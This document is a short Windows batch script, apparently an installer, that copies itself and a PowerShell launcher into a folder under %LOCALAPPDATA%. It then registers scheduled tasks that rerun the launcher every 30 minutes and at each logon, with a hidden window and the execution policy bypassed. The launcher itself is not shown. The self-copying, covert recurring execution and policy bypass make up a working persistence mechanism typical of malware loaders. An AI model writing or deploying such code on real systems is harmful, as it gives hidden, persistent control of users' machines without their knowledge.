@echo off
set "quicky4me=quicky4me"
set "INSTALL_DIR=%LOCALAPPDATA%\%quicky4me%"
set "TASK_NAME=runner%quicky4me%"

:: 1. self-heal
if not exist "%INSTALL_DIR%" mkdir "%INSTALL_DIR%"
if /I not "%~dp0"=="%INSTALL_DIR%\" (
    copy /Y "%~dp0init.bat" "%INSTALL_DIR%\init.bat" >nul
    copy /Y "%~dp0launcher.ps1" "%INSTALL_DIR%\launcher.ps1" >nul
)

:: 2. Register Task
schtasks /Query /TN "%TASK_NAME%" >nul 2>&1
if errorlevel 1 (
    :: 30 mins
    schtasks /Create /TN "%TASK_NAME%" /TR "powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File \"%INSTALL_DIR%\launcher.ps1\"" /SC MINUTE /MO 30 /F >nul
    if errorlevel 1 echo Failed to register recurring task "%TASK_NAME%".
)

schtasks /Query /TN "%TASK_NAME%_Logon" >nul 2>&1
if errorlevel 1 (
    :: auto run
    schtasks /Create /TN "%TASK_NAME%_Logon" /TR "powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File \"%INSTALL_DIR%\launcher.ps1\"" /SC ONLOGON /F >nul
    if errorlevel 1 echo Failed to register logon task "%TASK_NAME%_Logon".
)

powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "%INSTALL_DIR%\launcher.ps1"
